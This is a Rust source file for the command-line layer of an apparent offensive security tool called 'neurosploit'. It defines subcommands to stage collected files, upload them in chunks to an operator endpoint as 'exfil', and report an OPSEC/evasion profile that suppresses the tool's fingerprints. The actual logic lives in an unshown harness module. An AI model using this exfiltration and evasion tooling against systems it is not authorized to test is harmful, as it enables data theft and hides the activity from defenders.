//! `neurosploit collect|exfil|evasion` — collection, exfiltration, OPSEC.

use clap::Subcommand;
use serde_json::{json, Value};
use std::path::{Path, PathBuf};
use std::time::SystemTime;

#[derive(Subcommand)]
pub enum CollectCmd {
    /// Show the recommended collection checklist for a context.
    Plan {
        #[arg(long, default_value = "web")]
        context: String,
        #[arg(long)]
        json: bool,
    },
    /// Stage a local file with SHA-256 + sensitivity into the run manifest.
    Add {
        #[arg(long)]
        file: String,
        #[arg(long, default_value = "file")]
        kind: String,
        #[arg(long, default_value = "")]
        host: String,
        #[arg(long, default_value = "")]
        session: String,
        #[arg(long, default_value = "")]
        note: String,
        #[arg(long)]
        run: Option<String>,
        #[arg(long)]
        json: bool,
    },
    /// List the staged collection manifest.
    List {
        #[arg(long)]
        run: Option<String>,
        #[arg(long)]
        json: bool,
    },
    /// Verify local staged files still match their recorded hashes.
    Verify {
        #[arg(long)]
        run: Option<String>,
        #[arg(long)]
        json: bool,
    },
}

#[derive(Subcommand)]
pub enum ExfilCmd {
    /// Summarize what is staged and whether exfil is gated.
    Plan {
        #[arg(long)]
        run: Option<String>,
        #[arg(long)]
        json: bool,
    },
    /// Upload a file to an operator endpoint in chunks (size-capped, gated).
    Upload {
        #[arg(long)]
        file: String,
        #[arg(long)]
        endpoint: String,
        #[arg(long)]
        token: Option<String>,
        #[arg(long, default_value_t = 65536)]
        chunk: usize,
        #[arg(long = "max-bytes", default_value_t = 5_242_880)]
        max_bytes: usize,
        #[arg(long, default_value_t = 60)]
        timeout: u64,
        #[arg(long)]
        json: bool,
    },
}

#[derive(Subcommand)]
pub enum EvasionCmd {
    /// Show the current OPSEC/evasion profile.
    Profile {
        #[arg(long)]
        json: bool,
    },
    /// Self-check: which NeuroSploit fingerprints are suppressed right now.
    Selfcheck {
        #[arg(long)]
        json: bool,
    },
}

fn resolve_run(spec: Option<&str>) -> Option<PathBuf> {
    if let Some(s) = spec {
        let p = PathBuf::from(s);
        if p.is_dir() {
            return Some(p);
        }
        for base in ["runs", ".neurosploit/runs"] {
            let q = Path::new(base).join(s);
            if q.is_dir() {
                return Some(q);
            }
        }
        return None;
    }
    let rd = std::fs::read_dir("runs").ok()?;
    let mut best: Option<(SystemTime, PathBuf)> = None;
    for e in rd.flatten() {
        let p = e.path();
        if !p.is_dir() || !e.file_name().to_string_lossy().starts_with("ns-") {
            continue;
        }
        let Ok(md) = e.metadata() else { continue };
        let Ok(m) = md.modified() else { continue };
        if best.as_ref().map(|(t, _)| m > *t).unwrap_or(true) {
            best = Some((m, p));
        }
    }
    best.map(|(_, p)| p)
}

pub async fn handle_collect(cmd: CollectCmd) -> anyhow::Result<()> {
    let out: Value = match cmd {
        CollectCmd::Plan { context, .. } => {
            json!({ "context": context, "checklist": harness::collect::plan(&context) })
        }
        CollectCmd::Add {
            file, kind, host, session, note, run, ..
        } => {
            let wd = resolve_run(run.as_deref())
                .ok_or_else(|| anyhow::anyhow!("no run directory found — pass --run <dir>"))?;
            let wd = wd.display().to_string();
            let item = harness::collect::stage_file(
                &wd,
                Path::new(&file),
                &kind,
                &host,
                &session,
                &note,
            )
            .map_err(|e| anyhow::anyhow!(e))?;
            json!({ "ok": true, "item": item })
        }
        CollectCmd::List { run, .. } => {
            let wd = resolve_run(run.as_deref());
            let items = harness::collect::load(wd.as_deref().and_then(|p| p.to_str()));
            json!({ "run": wd.map(|p| p.display().to_string()), "total": items.len(), "items": items })
        }
        CollectCmd::Verify { run, .. } => {
            let wd = resolve_run(run.as_deref())
                .ok_or_else(|| anyhow::anyhow!("no run directory found — pass --run <dir>"))?;
            let report = harness::collect::verify(wd.to_str());
            json!({ "run": wd.display().to_string(), "report": report })
        }
    };
    println!(
        "{}",
        serde_json::to_string_pretty(&out).unwrap_or_else(|_| "{}".into())
    );
    Ok(())
}

pub async fn handle_exfil(cmd: ExfilCmd) -> anyhow::Result<()> {
    let out: Value = match cmd {
        ExfilCmd::Plan { run, .. } => {
            let wd = resolve_run(run.as_deref());
            harness::exfil::plan(wd.as_deref().and_then(|p| p.to_str()))
        }
        ExfilCmd::Upload {
            file,
            endpoint,
            token,
            chunk,
            max_bytes,
            timeout,
            ..
        } => {
            let data = std::fs::read(&file).map_err(|e| anyhow::anyhow!("{file}: {e}"))?;
            let token = token
                .or_else(|| std::env::var("NEUROSPLOIT_EXFIL_TOKEN").ok())
                .unwrap_or_default();
            let name = Path::new(&file)
                .file_name()
                .map(|n| n.to_string_lossy().to_string())
                .unwrap_or_else(|| "upload.bin".into());
            let report = harness::exfil::upload_https(
                &endpoint,
                &token,
                &name,
                &data,
                chunk,
                max_bytes,
                timeout,
            )
            .await
            .map_err(|e| anyhow::anyhow!(e))?;
            json!({ "ok": true, "result": report })
        }
    };
    println!(
        "{}",
        serde_json::to_string_pretty(&out).unwrap_or_else(|_| "{}".into())
    );
    Ok(())
}

pub async fn handle_evasion(cmd: EvasionCmd) -> anyhow::Result<()> {
    let out: Value = match cmd {
        EvasionCmd::Profile { .. } => json!({ "profile": harness::evasion::profile() }),
        EvasionCmd::Selfcheck { .. } => harness::evasion::selfcheck(),
    };
    println!(
        "{}",
        serde_json::to_string_pretty(&out).unwrap_or_else(|_| "{}".into())
    );
    Ok(())
}
